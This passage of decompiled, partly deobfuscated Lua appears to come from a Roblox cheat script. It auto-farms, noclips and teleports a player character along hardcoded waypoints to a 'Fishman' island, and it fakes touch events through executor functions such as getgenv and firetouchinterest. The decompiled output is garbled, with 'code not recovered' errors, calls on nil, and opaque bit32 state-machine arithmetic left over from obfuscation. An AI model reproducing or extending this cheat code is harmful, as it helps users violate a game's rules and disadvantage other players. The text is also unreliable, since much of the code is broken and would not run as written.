								s3_4 = upv4.AssemblyLinearVelocity.X
								s2_41 = s1_2 + 90562972 == 468160822
								if s16_2 <= s37 then
									s44 = s32 - s2_41
									s1_4 = s1_2 + 608089949
									s2_55 = 3925072250
									s800001_9 = s2_55
									s800002_1 = 3674764827
									s2_43 = Vector3.new(s44.X, 0, s44.Z)
									if s2_43 then
										s3_4 = s2_43.Magnitude
										s4_1 = s44.Magnitude
										if s4_1 == 0 then
											s4_1 = 0.001
										end
										local s2_59 = Vector3.new
										local s5_22 = r5
										local t1611_2506_1_1 = bit32.band(s800001_9, 4294967295)
										local t1611_2506_2_1 = bit32.band(s5_22, 4294967295)
										local t1611_2506_3_1 = bit32.band(t1611_2506_1_1, 65535)
										local t1611_2506_4_1 = bit32.rshift(t1611_2506_1_1, 16)
										local t1611_2506_5_1 = bit32.band(t1611_2506_2_1, 65535)
										s800001 = bit32.band(t1611_2506_3_1 * t1611_2506_5_1 + bit32.lshift(bit32.band(t1611_2506_3_1 * bit32.rshift(t1611_2506_2_1, 16) + t1611_2506_4_1 * t1611_2506_5_1, 65535), 16), 4294967295)
										bodyGyro.CFrame = CFrame.new(upv4.Position, (s2_59(s32.X, upv4.Position.Y, s32.Z)))
										s5_6 = s1_4 + r5
										s1_1 = s5_6
										if r13 then
											if s4_1 <= r14 then
												getgenv().ForceDisableFastWalk = true
												s2_26 = getgenv()
												state = 191
											else
												if s3_4 <= r14 then
													getgenv().ForceDisableFastWalk = true
													s2_26 = getgenv()
													state = 191
												else
													return updateWaterOverride()
												end
											end
										else
											return updateWaterOverride()
										end
									else
										s6_16 = 0
										state = 194
									end
								else
									s0 = nil + 30
									state = 170
								end
							end
						elseif state == 133 then
							(nil )(s5_1, 3261234600)
							return nil, nil
						elseif state == 19 then
							local s4_6 = workspace
							local raycast = s4_6.Raycast
							s16_3 = r3
							s15 = table.pack(table.unpack(t1070_479_1, 1, t1070_479_1.n))
							s6_6 = raycast(s4_6, nil, s15, s16_3)
							if s6_6 then
								state = 22
							else
								local s4_7 = workspace
								s16_3 = r3
								s15 = nil
								s6_6 = s4_7:Raycast(nil, s15, s16_3)
								if s6_6 then
									state = 22
								else
									s26 = workspace:Raycast(nil, nil, r3)
									s6_6 = s26
									if s6_6 then
										state = 22
									else
										upv6.ClimbStartTime = nil
										upv6.ClimbTopY = nil
										upv6.ClimbRoseAt = nil
										s800002_1 = 3611856774
										state = 66
									end
								end
							end
						elseif state == 22 then
							if s6_6.Instance then
								instance = s6_6.Instance
								normal = s6_6.Normal
								s4_8 = instance.CollisionGroup:match("Barrier") ~= nil
								s800002_1 = s800002 - s800001
								s2_23 = upv15(instance)
								s7_5 = instance.Transparency == 1
								if s7_5 then
									s7_5 = not s2_23
								end
								local s10_4 = math.abs
								local t1028_1038_1 = table.pack(normal:Dot(Vector3.new(0, 1, 0)))
								s37_1 = table.pack(table.unpack(t1028_1038_1, 1, t1028_1038_1.n))
								s3_11 = s10_4(table.unpack(t1028_1038_1, 1, t1028_1038_1.n)) >= 0.75
								s10_5 = instance.Parent:FindFirstChild("Humanoid") ~= nil
								if not (s10_5) then
									s10_5 = instance.Parent.Parent
									if s10_5 then
										s10_5 = instance.Parent.Parent:FindFirstChild("Humanoid") ~= nil
										s1_1 = s1_1 + r5 - 75020701
									end
								end
								s2_37 = not s4_8
								if s4_8 then
									state = 36
								else
									local function chooseNextState5()
										upv6.ClimbStartTime = nil
										upv6.ClimbTopY = nil
										upv6.ClimbRoseAt = nil
										s1_1 += r5
										s1_1 -= 75020701
										state = 66
									end
									if s7_5 then
										chooseNextState5()
									else
										if s3_11 then
											chooseNextState5()
										else
											if s10_5 then
												chooseNextState5()
											else
												isClimbingWall = true
												s10_5 = upv4.CFrame.UpVector
												local cFrame = upv4.CFrame
												local s4_13 = r5
												local t401_1396_1_1 = bit32.band(s800002_1, 4294967295)
												local t401_1396_2_1 = bit32.band(s4_13, 4294967295)
												local t401_1396_3_1 = bit32.band(t401_1396_1_1, 65535)
												local t401_1396_4_1 = bit32.rshift(t401_1396_1_1, 16)
												local t401_1396_5_1 = bit32.band(t401_1396_2_1, 65535)
												s800002_1 = bit32.band(t401_1396_3_1 * t401_1396_5_1 + bit32.lshift(bit32.band(t401_1396_3_1 * bit32.rshift(t401_1396_2_1, 16) + t401_1396_4_1 * t401_1396_5_1, 65535), 16), 4294967295)
												s18 = cFrame.LookVector
												s2_37 = 15 * s33
												s7_5 = math.max
												s1_1 += r5
												s3_11 = r5
												state = 36
											end
										end
									end
								end
							else
								upv6.ClimbStartTime = nil
								upv6.ClimbTopY = nil
								upv6.ClimbRoseAt = nil
								s800002_1 = 3611856774
								state = 66
							end
						elseif state == 36 then
							local t1037_1270_1_1 = bit32.band(s800001, 4294967295)
							local t1037_1270_2_1 = bit32.band(s3_11, 4294967295)
							local t1037_1270_3_1 = bit32.band(t1037_1270_1_1, 65535)
							local t1037_1270_4_1 = bit32.rshift(t1037_1270_1_1, 16)
							local t1037_1270_5_1 = bit32.band(t1037_1270_2_1, 65535)
							s800001_5 = bit32.band(t1037_1270_3_1 * t1037_1270_5_1 + bit32.lshift(bit32.band(t1037_1270_3_1 * bit32.rshift(t1037_1270_2_1, 16) + t1037_1270_4_1 * t1037_1270_5_1, 65535), 16), 4294967295)
							s7_8 = s7_5(0.5, s2_37 * 1.5)
							if s800001_5 ~= 429204428 then
								s37_1 = upv4.Position + s10_5 * 5
								s35_2 = workspace:Raycast(s37_1, s18 * s5_1, r3)
								s2_47 = upv14
								if s2_47 then
									upv14(s37_1, s18 * s5_1, Color3.new(1, 1, 1))
									if s35_2 then
										if s35_2.Instance then
											localPlayer = game.Players.LocalPlayer
											s2_52 = upv16
											if s2_52 then
												s5_20 = rawget(upv16, "ClimbingObject")
												if upv6.ClimbStartTime then
													if s5_20 then
														return nil, "unpack"
													else
														if nil < "WaitForChild" then
															y2 = upv4.Position.Y
															climbTopY = upv6.ClimbTopY
															if climbTopY then
																s12_1 = 0.5
																if climbTopY + s12_1 < y2 then
																	s12_1 = markClimbRose(s12_1)
																end
																s3_23 = os.clock()
																s4_26 = upv6.ClimbRoseAt
																if not (s4_26) then
																	s1_1 = nil + nil
																	s4_26 = s12_1()
																end
																s3_25 = s3_23 - s4_26
																local s4_28 = getgenv()
																s800001_8 = bit32.band(s800001_5, r5)
																s3_28 = s3_25 > (s4_28.ClimbStallWait or 0.5)
																s1_7 = s1_1 + r5
																local climbStartTime = upv6.ClimbStartTime
																local s4_31 = os.clock() - climbStartTime
																if getgenv().ClimbGiveUp then
																end
																if s3_28 then
																	local s800001_13 = s800001_13
																	r22()
																	local s3_33 = s11 + -normal * 5
																	s4_30 = upv4.Position.Y
																	local tmp1 = workspace:Raycast(Vector3.new(s3_33.X, s4_30 + 500, s3_33.Z), Vector3.new(0, -2000, 0), r3)
																	if tmp1 then
																		s800001_13 = 87326801
																		if tmp1.Instance then
																			s3_32 = s800001_13 ~= 6326672
																			state = 238
																		else
																			state = 232
																		end
																	else
																		state = 232
																	end
																	s800001_13 = s800001_13
																else
																	if s5_20 then
																		if s5_20.Enabled then
																			if not (s5_20.Enabled) then
																				local s3_29 = s6_6.Position + normal * s7_8
																				upv4.CFrame = CFrame.new(s3_29, s3_29 - normal)
																			end
																			bodyVelocity.Velocity = Vector3.zero
																			if upv6.Gyro then
																				local exitBranch = setCFrame()
																				if exitBranch == 3 then
																					return
																				end
																			else
																			end
																			return
																		else
																			s2_63 = pcall
																			s3_4 = s800002_1 + 1746046810
																			s4_34 = function()
																				local t2 = require
																				local t4 = localPlayer.Backpack
																				s3_4 = 225306928
																				t2(t4.InputCallbacks.Climb).PC_Activate(upv16)
																			end
																			s13_2 = s800001_8 ~= 433103994
																			if s13_2 then
																				s3_4 = 3822534408
																				s2_63(s4_34)
																				state = 224
																			else
																				s3_4 = s13_2 - 0.05
																				if not (s3_4 <= s11.Y) then
																					local s2_65 = bodyVelocity
																					s2_65.Velocity = Vector3.zero
																					s2_65.AssemblyLinearVelocity = Vector3.zero
																					return
																				end
																				upv6.ClimbStartTime = nil
																				upv6.ClimbTopY = nil
																				upv6.ClimbRoseAt = nil
																				s800002_7 = s800002_1 // r5
																				local rotation = upv4.CFrame.Rotation
																				upv4.CFrame = CFrame.new(s11) * rotation
																				upv18()
																				if upv6.Gyro then
																					local s800001_14 = s800001_8 - r5
																					local s8_4 = CFrame.new
																					s3_4 = upv4.Position
																					upv6.Gyro.CFrame = s8_4(s3_4, upv4.Position - normal)
																					s1_7 = s1_7 + r5 - 75020701
																					s800001_8 = bit32.bxor(s800001_14, 4219946595)
																				end
																				s800002_1 = s800002_7 + 2578123916
																				s1_1 = s1_7 - 75020701
																				s800001 = s800001_8 + 3918745578
																				s800002_1 -= 3261234600
																				s1_1 -= 75020701
																				state = 66
																			end
																		end
																	else
																		local s3_29 = s6_6.Position + normal * s7_8
																		upv4.CFrame = CFrame.new(s3_29, s3_29 - normal)
																		bodyVelocity.Velocity = Vector3.zero
																		if upv6.Gyro then
																			local exitBranch = setCFrame()
																			if exitBranch == 3 then
																				return
																			end
																		else
																		end
																		return
																	end
																end
															else
																return nil, "unpack"
															end
														else
															state = 202
														end
													end
												else
													return runLocalPlayer()
												end
											else
												error("code not recovered")
												s2_52()
												return nil, "AutoFishing"
											end
										else
											state = 40
										end
									else
										state = 40
									end
								else
									state = 133
								end
							else
								return nil, "unpack"
							end
						elseif state == 66 then
							s3_4 = upv10
							s4_11 = { s3_4 }
							s13_1 = RaycastParams.new()
							s3_4 = Enum.RaycastFilterType
							s3_4 = s3_4.Exclude
							s13_1.FilterType = s3_4
							s6_10 = 15
							s5_12 = 1
							s14_1 = nil
							local function chooseNextState6()
								s13_1.FilterDescendantsInstances = s4_11
								local s5_16 = workspace
								s3_4 = s5_16
								s14_1 = s5_16.Raycast(s3_4, s11, Vector3.new(0, -2000, 0), s13_1)
								if s14_1 then
									if s14_1.Instance then
										s3_4 = s14_1.Instance
										s2_45 = s3_4.CollisionGroup:match("Barrier") ~= nil
										s5_18 = upv15(s3_4)
										if s3_4.Transparency == 1 then
											state = 76
										else
											if not s3_4.CanCollide then
												state = 76
											else
												if s2_45 then
													state = 76
												else
													state = 82
												end
											end
										end
									else
										state = 82
									end
								else
									state = 82
								end
							end
							if 1 <= 0 then
								if s5_12 >= s6_10 then
									chooseNextState6()
								else
									state = 82
								end
							else
								if s5_12 <= s6_10 then
									chooseNextState6()
								else
									state = 82
								end
							end
						elseif state == 76 then
							while true do
								if s5_18 then
									break
								else
									table.insert(s4_11, s3_4)
									s14_1 = nil
									local function raycast2()
										s13_1.FilterDescendantsInstances = s4_11
										local s5_16 = workspace
										s3_4 = s5_16
										s14_1 = s5_16.Raycast(s3_4, s11, Vector3.new(0, -2000, 0), s13_1)
										if s14_1 then
											if s14_1.Instance then
												s3_4 = s14_1.Instance
												s2_45 = s3_4.CollisionGroup:match("Barrier") ~= nil
												s5_18 = upv15(s3_4)
												if s3_4.Transparency == 1 then
													return 2
												else
													if not s3_4.CanCollide then
														return 2
													else
														if s2_45 then
															return 2
														else
															return 1
														end
													end
												end
											else
												return 1
											end
										else
											return 1
										end
									end
									if R_1 <= 0 then
										if v_1 >= q_1 then
											local exitBranch = raycast2()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										else
											break
										end
									else
										if v_1 <= q_1 then
											local exitBranch = raycast2()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										else
											break
										end
									end
								end
							end
							state = 82
						elseif state == 82 then
							if s14_1 and s14_1.Instance then
								s3_4 = r5
								s3_4 = s800001 // s3_4
								s800001_4 = s3_4
								y3 = s14_1.Position.Y
								s3_4 = r7.HoverHeight or 3
								s5_17 = upv20(y3 + s3_4, s32.Y)
								s3_4 = upv4.Position.Y
								if s3_4 <= s5_17 then
									s11 = Vector3.new(s11.X, s5_17, s11.Z)
								else
									s11 = Vector3.new(s11.X, math.max(s5_17, s3_4 - math.max(r9 * s33 * 2, 3)), s11.Z)
									s800002_1 = bit32.bxor(s800002_1 - s1_1, 1782882541)
								end
								s800001 = s800001_4 + 3925072198
							end
							s3_4 = upv17
							local s9_4 = upv17(upv4, s11)
							s2_9 = upv4
							local rotation = upv4.CFrame.Rotation
							s6_13 = CFrame.new(s9_4) * rotation
							s7_11 = s800002_1
							s3_4 = not s3_4
							if s3_4 then
								s2_9.WaterOverride = false
								upv21()
								s2_13 = getgenv()
								s6_5 = getgenv().TpFaceMouseOn or 0
								s2_13.TpFaceMouseOn = s6_5 + 1
								r22()
								upv4.CFrame = cFrame + r11
								upv4.AssemblyLinearVelocity = Vector3.zero
								upv4.AssemblyAngularVelocity = Vector3.zero
								bodyVelocity.Velocity = Vector3.zero
								upv8()
								upv6.Enabled = false
								upv21()
								s2_21 = task.delay
								s5_10 = getgenv().TpFaceMouseHold or 0.1
								local s7_9 = function()
									upv22()
								end
								s2_21(s5_10, s7_9)
								s2_15 = task.delay
								s7_2 = function()
									getgenv().ForceDisableFastWalk = false
								end
								s2_15(0.05, s7_2)
								return
							else
								s3_4 = s1_1 + s7_11
								s1_3 = s3_4
								s3_4 = not s4_11
								s3_4 = not s3_4
								s2_9.CFrame = s6_13
								s3_4 = upv4.AssemblyLinearVelocity.X
								s2_50 = s1_3 + 90562972 == 468160822
								if s16_3 <= s37_1 then
									s44 = s32 - s2_50
									s1_1 = s1_3 + 608089949
									s800001 = 3925072250
									s800002_1 = 3674764827
									state = 93
								else
									s0 = nil + 30
									state = 170
								end
							end
						elseif state == 93 then
							s3_4 = s44.X
							s2_4 = Vector3.new(s3_4, 0, s44.Z)
							s3_4 = not s2_4
							s3_4 = not s3_4
							if s3_4 then
								s3_4 = s2_4.Magnitude
								s4_1 = s44.Magnitude
								if s4_1 == 0 then
									s4_1 = 0.001
								end
								local s2_7 = Vector3.new
								local s5_5 = r5
								local t1611_218_1_1 = bit32.band(s800001, 4294967295)
								local t1611_218_2_1 = bit32.band(s5_5, 4294967295)
								local t1611_218_3_1 = bit32.band(t1611_218_1_1, 65535)
								local t1611_218_4_1 = bit32.rshift(t1611_218_1_1, 16)
								local t1611_218_5_1 = bit32.band(t1611_218_2_1, 65535)
								s800001 = bit32.band(t1611_218_3_1 * t1611_218_5_1 + bit32.lshift(bit32.band(t1611_218_3_1 * bit32.rshift(t1611_218_2_1, 16) + t1611_218_4_1 * t1611_218_5_1, 65535), 16), 4294967295)
								bodyGyro.CFrame = CFrame.new(upv4.Position, (s2_7(s32.X, upv4.Position.Y, s32.Z)))
								s5_6 = s1_1 + r5
								s1_1 = s5_6
								local function setVelocity()
									s3_4 = s44.X
									s2_10 = Vector3.new(s3_4, 0, s44.Z)
									s3_4 = s2_10.Magnitude
									if s3_4 > 0.001 then
										s3_4 = bodyVelocity
										s3_4.Velocity = s2_10.Unit * r9
										return
									end
									bodyVelocity.Velocity = Vector3.zero
									error("code not recovered")
								end
								if r13 then
									local function updateForceDisableFastWalk()
										getgenv().ForceDisableFastWalk = true
										s2_9 = getgenv()
										s2_9.WaterOverride = false
										upv21()
										s2_13 = getgenv()
										s6_5 = getgenv().TpFaceMouseOn or 0
										s2_13.TpFaceMouseOn = s6_5 + 1
										r22()
										upv4.CFrame = cFrame + r11
										upv4.AssemblyLinearVelocity = Vector3.zero
										upv4.AssemblyAngularVelocity = Vector3.zero
										bodyVelocity.Velocity = Vector3.zero
										upv8()
										upv6.Enabled = false
										upv21()
										s2_21 = task.delay
										s5_10 = getgenv().TpFaceMouseHold or 0.1
										local s7_9 = function()
											upv22()
										end
										s2_21(s5_10, s7_9)
										s2_15 = task.delay
										s7_2 = function()
											getgenv().ForceDisableFastWalk = false
										end
										s2_15(0.05, s7_2)
									end
									if s4_1 <= r14 then
										updateForceDisableFastWalk()
									else
										if s3_4 <= r14 then
											updateForceDisableFastWalk()
										else
											if s4_1 <= r12 then
												error("code not recovered")
											end
											if r15 and s3_4 <= r12 then
												getgenv().WaterOverride = false
												return nil
											end
											upv22()
											if r15 then
												return setVelocity()
											end
											local unit = s44.Unit
											s3_4 = bodyVelocity
											;(nil )("ActionKey")
											s3_4.Velocity = unit * s5_6
										end
									end
								else
									if s4_1 <= r12 then
										error("code not recovered")
									end
									if r15 and s3_4 <= r12 then
										getgenv().WaterOverride = false
										return nil
									end
									upv22()
									if r15 then
										return setVelocity()
									end
									local unit = s44.Unit
									s3_4 = bodyVelocity
									;(nil )("ActionKey")
									s3_4.Velocity = unit * s5_6
								end
							else
								s2_4.TpFaceMouseOn = 0 + 1
								r22()
								upv4.CFrame = cFrame + r11
								upv4.AssemblyLinearVelocity = Vector3.zero
								upv4.AssemblyAngularVelocity = Vector3.zero
								bodyVelocity.Velocity = Vector3.zero
								upv8()
								upv6.Enabled = false
								upv21()
								s2_6 = task.delay
								s5_4 = getgenv().TpFaceMouseHold or 0.1
								local s7_1 = function()
									upv22()
								end
								s2_6(s5_4, s7_1)
								s2_15 = task.delay
								s7_2 = function()
									getgenv().ForceDisableFastWalk = false
								end
								s2_15(0.05, s7_2)
							end
							return
						elseif state == 40 then
							r22()
							local s4_15 = Vector3.new(s11.X, upv4.Position.Y + 10, s11.Z) + s18 * math.max(1.5, s45 * 2)
							local s800001_7 = bit32.bor(s800001_5, r5)
							s11 = upv17(upv4, s4_15)
							local rotation = upv4.CFrame.Rotation
							upv4.CFrame = CFrame.new(s11) * rotation
							upv18()
							s800001_8 = s800001_7 - 2409443407
							s800001 = s800001_8 + 3918745578
							s800002_1 -= 3261234600
							s1_1 -= 75020701
							state = 66
						end
					end
				end
				r5 = 75020701
				upv6.Conn = connect(r20, r21_1)
				return
			end
			return
		end
	end)(r35, r34, r133, next, r69, "1", r70, r134, r23, r132, r22, r100, r27, r84, r28, "image", r30, r167, r102, "k", r48)
	TweenToSP = function(...)
		local r2
		if game.PlaceId ~= 3978370137 then
			r2 = nil
			if game.PlaceId == 7465136166 then
				r2 = CFrame.new(
					7116.44482,
					56.272747,
					10550.7393,
					-0.999996185,
					-6.44237774e-09,
					0.00276109553,
					-6.63377708e-09,
					1,
					-6.93109214e-08,
					-0.00276109553,
					-6.93289763e-08,
					-0.999996185
				)
			end
		else
			r2 = CFrame.new(
				7830.51611,
				-2143.83179,
				-17298.5742,
				0.0274390467,
				-2.41571457e-10,
				0.999623477,
				-1.07395523e-10,
				1,
				2.44610388e-10,
				-0.999623477,
				-1.14066964e-10,
				0.0274390467
			)
		end
		local r3 = TweenToCFrame
		local r4 = { CFrame = r2 }
		local TweenSpeedMaster = getgenv().TweenSpeedMaster
		r4.Speed = TweenSpeedMaster or 110
		r4.StopDistance = 3
		r4.TeleportOnClose = true
		r4.TeleportDistance = 10
		r3(r4)
	end
	TweenFishmanSetSpawn = function(...)
		TweenToCFrame({
			CFrame = CFrame.new(
				7978.89844,
				-2152.83203,
				-17073.1523,
				-0.594854772,
				-2.24747136e-08,
				-0.803833187,
				-4.58938798e-09,
				1,
				-2.45631728e-08,
				0.803833187,
				-1.09224185e-08,
				-0.594854772
			),
			Speed = getgenv().TweenSpeedMaster or 110,
			StopDistance = 5,
			TeleportOnClose = true,
			TeleportDistance = 5,
		})
	end
	r9_28 = 1793.72681
	r10_22 = -92.76199
	r140_1 = {
		[1] = CFrame.new(1840.107666015625, 0.39999952912330627, -12065.857421875),
		[2] = CFrame.new(1839.2513427734375, 4.0750088691711426, -12169.765625),
		[3] = CFrame.new(1840.6732177734375, 0.39999952912330627, -12194.849609375),
		[4] = CFrame.new(1836.334716796875, -93.925025939941406, -12197.5751953125),
		[5] = CFrame.new(1836.030517578125, -93.925025939941406, -12212.1796875),
		[6] = CFrame.new(1797.158447265625, -93.925025939941406, -12211.96875),
		[7] = CFrame.new(1797.5447998046875, -93.925025939941406, -12220.732421875),
		[8] = CFrame.new(1766.9853515625, -93.925025939941406, -12220.3349609375),
		[9] = CFrame.new(1766.9853515625, -78.586860656738281, -12220.3349609375),
		[10] = CFrame.new(1767.556884765625, -78.635017395019531, -12229.681640625),
		[11] = CFrame.new(1780.388427734375, -93.925025939941406, -12241.30078125),
		[12] = CFrame.new(1778.657470703125, -93.925018310546875, -12276.439453125),
		[13] = CFrame.new(1811.5390625, -93.925018310546875, -12276.521484375),
		[14] = CFrame.new(1811.4912109375, -93.925018310546875, -12298.3359375),
		[15] = CFrame.new(1847.0653076171875, -93.925018310546875, -12298.779296875),
		[16] = CFrame.new(1847.382568359375, -93.925018310546875, -12306.6259765625),
		[17] = CFrame.new(1822.86474609375, -93.925018310546875, -12306.5029296875),
		[18] = CFrame.new(1820.7886962890625, -93.925025939941406, -12320.0830078125),
		[19] = CFrame.new(1820.9337158203125, -77.593971252441406, -12318.828125),
		[20] = CFrame.new(1821.0450439453125, -76.780654907226562, -12327.599609375),
		[21] = CFrame.new(1821.0450439453125, -92.591453552246094, -12327.599609375),
		[22] = CFrame.new(r9_28, r10_22, -12327.4541, -1, 0, 0, 0, 1, 0, 0, 0, -1),
	}
	makeTweenToFishManIsland = function()
		return function(...)
			local r2, r3, r4 = ipairs(r140)
			local gen71 = __astra_forgen(r2, r3, r4)
			local ok2, v2_2, v2_3 = gen71()
			if not ok2 then
				return
			end
			local r3_1 = v2_2
			local r4_1 = v2_3
			while getgenv().autofarm do
				local r13 = r3_1 == 1 or r3_1 == 2
				local r15 = getgenv().FishmanWalkOnWater ~= false
				if r15 then
					if r97 then
						local r6_1 = r97()
						local r7_1 = getgenv().FishmanSurfaceLift or getgenv().WaterPlaneOffset or 8
						if type(r6_1) ~= "number" then
							if r3_1 >= 2 then
								getgenv().ForceNoClipReal = true
							end
						elseif r6_1 < r4_1.Position.Y then
							local r8 = r6_1 + r7_1
							if r4_1.Position.Y < r8 then
								local Rotation = r4_1.Rotation
								r4_1 = CFrame.new(r4_1.Position.X, r8, r4_1.Position.Z) * Rotation
								if r3_1 >= 2 then
									getgenv().ForceNoClipReal = true
								end
							elseif r3_1 >= 2 then
								getgenv().ForceNoClipReal = true
							end
						elseif r3_1 >= 2 then
							getgenv().ForceNoClipReal = true
						end
					elseif r3_1 >= 2 then
						getgenv().ForceNoClipReal = true
					end
				elseif r3_1 >= 2 then
					getgenv().ForceNoClipReal = true
				end
				local r6 = TweenToCFrame
				local r7 = {
					CFrame = r4_1,
					Speed = getgenv().TweenSpeedMaster or 50,
					StopDistance = getgenv().FishmanStopDistance or 1,
				}
				r7.TeleportOnClose = getgenv().FishmanTeleportOnClose ~= false
				r7.TeleportDistance = getgenv().FishmanTeleportDistance or 5
				r7.Raycast = r13
				r7.WalkOnWater = r15
				r6(r7)
				while true do
					task.wait()
					local Enabled = r69.Enabled
					local r7_2 = not Enabled
					if Enabled then
						if getgenv().autofarm then
							continue
						end
						break
					end
					if r7_2 then
						break
					end
				end
				if r69.Enabled then
					r70()
				end
				getgenv().ForceNoClipReal = false
				local ok1, v1_2, v1_3 = gen71()
				if ok1 then
					r3_1 = v1_2
					r4_1 = v1_3
					continue
				end
				break
			end
		end
	end
	TweenToFishManIsland = makeTweenToFishManIsland()
	makeTweenAboveFishman = function()
		return function(...)
			local r5 = CFrame.new(
				1815.63843,
				79.0749054,
				-12242.5322,
				0.964179814,
				-1.52146686e-08,
				-0.265249491,
				1.56775517e-08,
				1,
				-3.72064934e-10,
				0.265249491,
				-3.79972498e-09,
				0.964179814
			)
			r70()
			local r6 = TweenToCFrame
			local r7 = { CFrame = r5 }
			local TweenSpeedMaster = getgenv().TweenSpeedMaster
			local r9, r5_3, Character
			if TweenSpeedMaster then
				r7.Speed = TweenSpeedMaster
			else
				r7.Speed = 110
			end
			r7.StopDistance = 5
			r7.TeleportOnClose = true
			r7.TeleportDistance = 8
			r7.Raycast = true
			r7.WalkOnWater = true
			r6(r7)
			task.wait(0.1)
			r9 = r22.Character
			if r9 then
				r9 = r22.Character:FindFirstChild("HumanoidRootPart")
			end
			if r69.Enabled then
				while true do
					if r9 then
						if 0 < r9.Position.Y then
							r5_3 = r69
							break
						end
						task.wait(0.1)
						r9 = r22.Character
						if r9 then
							r9 = r22.Character:FindFirstChild("HumanoidRootPart")
						end
						if r69.Enabled then
							continue
						end
					end
					r5_3 = r69
					break
				end
			else
				r5_3 = r69
			end
			if r5_3.Enabled then
				r70()
				return
			end
		end
	end
	TweenAboveFishman = makeTweenAboveFishman()
	makeTweenToLeaveFishman = function()
		return function(...)
			local upv1, upv3, upv4 = r22_3, r70_1, r69_1
			if not (upv1.Character) then return end
			local humanoidRootPart = upv1.Character:FindFirstChild("HumanoidRootPart")
			if not (humanoidRootPart) then return end
			if -500 < humanoidRootPart.Position.Y then
				return
			end
			local r11 = CFrame.new(8577.102539, -2138.832031, -17091.052734, -0.098748, 0, -0.995112, 0, 1, 0, 0.995112, 0, -0.098748)
			local r12 = CFrame.new(8585.81641, -2136.12305, -17087.8145)
			local r13 = function(s19)
				local s1 = workspace
				local findFirstChild = s1.FindFirstChild
				local s21_1 = findFirstChild(s1, "Fishman")
				if s21_1 then
					local part2 = s21_1:FindFirstChild("Part2")
					if part2 then
						return part2
					end
					return (s21_1:FindFirstChild("Part"))
				end
				local s4 = ipairs
				if s19 + 384070716 == 22700337 then
					bit32.bxor(s19, 701753213)
				end
				for _, s3_2 in s4(workspace:GetChildren()) do
					if s3_2.Name:lower():find("fishman") and s3_2:FindFirstChild("Part2") then
						return s3_2.Part2
					end
				end
				return nil
			end
			local r14 = function()
				local s8 = upv1.Character
				if s8 then
					s8 = upv1.Character:FindFirstChild("HumanoidRootPart")
				end
				local s9 = r13(74891795)
				if s9 and s8 then
					firetouchinterest(s8, s9, 0)
					task.wait(0.05)
					firetouchinterest(s8, s9, 1)
					return
				end
			end
			upv3()
			local r2_1 = TweenToCFrame
			local r3 = { CFrame = r11 }
			local tweenSpeedMaster = getgenv().TweenSpeedMaster
			local r6_1, enabled, r2_3, r3_1, r5_1, r11_1, humanoidRootPart, humanoidRootPart2
			local function findHumanoidRootPart()
				task.wait(0.2)
				r11_1 += 1
				r14(445766503)
				if upv1.Character then
					humanoidRootPart = upv1.Character:FindFirstChild("HumanoidRootPart")
					if humanoidRootPart and not (humanoidRootPart.Position.Y > -500) and not (r11_1 >= 25) then
						return 2
					end
					return 1
				end
				return 1
			end
			local function tweenAboveFishmanIfLoaded()
				if not (r6_1) then return end
				if r6_1.Position.Y > -500 then
					TweenAboveFishman()
					return 3
				end
				upv3()
				r2_3 = TweenToCFrame
				r3_1 = { CFrame = r12 }
				r5_1 = getgenv().TweenSpeedMaster
				r5_1 = r5_1 or 110
				r3_1.Speed = r5_1
				r3_1.StopDistance = 2
				r3_1.TeleportOnClose = true
				r3_1.TeleportDistance = 4
				r3_1.Raycast = true
				r3_1.WalkOnWater = true
				r3_1.CancelIfAboveY = -500
				r2_3(r3_1)
				r11_1 = 0
				while true do
					local exitBranch = findHumanoidRootPart()
					if exitBranch == 1 then
						break
					elseif exitBranch == 2 then
						continue
					end
				end
				upv3()
				if upv1.Character then
					humanoidRootPart2 = upv1.Character:FindFirstChild("HumanoidRootPart")
					if humanoidRootPart2 and humanoidRootPart2.Position.Y > -500 then
						TweenAboveFishman()
						return 3
					end
				end
				return 3
			end
			local function runTweenAboveFishman()
				if r6_1.Position.Y > -500 then
					TweenAboveFishman()
					return
				end
				upv3()
				r2_3 = TweenToCFrame
				r3_1 = { CFrame = r12 }
				r5_1 = getgenv().TweenSpeedMaster
				r5_1 = r5_1 or 110
				r3_1.Speed = r5_1
				r3_1.StopDistance = 2
				r3_1.TeleportOnClose = true
				r3_1.TeleportDistance = 4
				r3_1.Raycast = true
				r3_1.WalkOnWater = true
				r3_1.CancelIfAboveY = -500
				r2_3(r3_1)
				r11_1 = 0
				while true do
					task.wait(0.2)
					r11_1 += 1
					r14(445766503)
					if upv1.Character then
						humanoidRootPart = upv1.Character:FindFirstChild("HumanoidRootPart")
						if humanoidRootPart and not (humanoidRootPart.Position.Y > -500) and not (r11_1 >= 25) then
							continue
						end
						break
					end
					break
				end
				upv3()
				if upv1.Character then
					humanoidRootPart2 = upv1.Character:FindFirstChild("HumanoidRootPart")
					if humanoidRootPart2 and humanoidRootPart2.Position.Y > -500 then
						TweenAboveFishman()
						return
					end
				end
				return
			end
			if tweenSpeedMaster then
				r3.Speed = tweenSpeedMaster
				r3.StopDistance = 4
				r3.TeleportOnClose = true
				r3.TeleportDistance = 6
				r3.Raycast = true
				r3.WalkOnWater = true
				r3.CancelIfAboveY = -500
				r2_1(r3)
				local loopExit = nil
				while true do
					task.wait(0.1)
					r6_1 = upv1.Character
					if r6_1 then
						r6_1 = upv1.Character:FindFirstChild("HumanoidRootPart")
					end
					enabled = upv4.Enabled
					if enabled then
						if r6_1 then
							if -500 < r6_1.Position.Y then
								loopExit = 2
								break
							end
							continue
						end
						loopExit = 1
						break
					end
					break
				end
				if loopExit ~= 1 then
					if loopExit == 2 then
						if tweenAboveFishmanIfLoaded() == 3 then
							return
						end
					elseif r6_1 then
						return runTweenAboveFishman()
					end
				end
			else
				r3.Speed = 110
				r3.StopDistance = 4
				r3.TeleportOnClose = true
				r3.TeleportDistance = 6
				r3.Raycast = true
				r3.WalkOnWater = true
				r3.CancelIfAboveY = -500
				r2_1(r3)
				task.wait(0.1)
				if upv1.Character then
					r6_1 = upv1.Character:FindFirstChild("HumanoidRootPart")
					enabled = upv4.Enabled
					if enabled then
						if r6_1 then
							if -500 < r6_1.Position.Y then
								if tweenAboveFishmanIfLoaded() == 3 then
									return
								end
							else
								local loopExit2 = nil
								while true do
									task.wait(0.1)
									r6_1 = upv1.Character
									local function computeResult9()
										if r6_1 then
											if -500 < r6_1.Position.Y then
												loopExit2 = 2
												return 1
											end
											return 2
										end
										loopExit2 = 1
										return 1
									end
									if r6_1 then
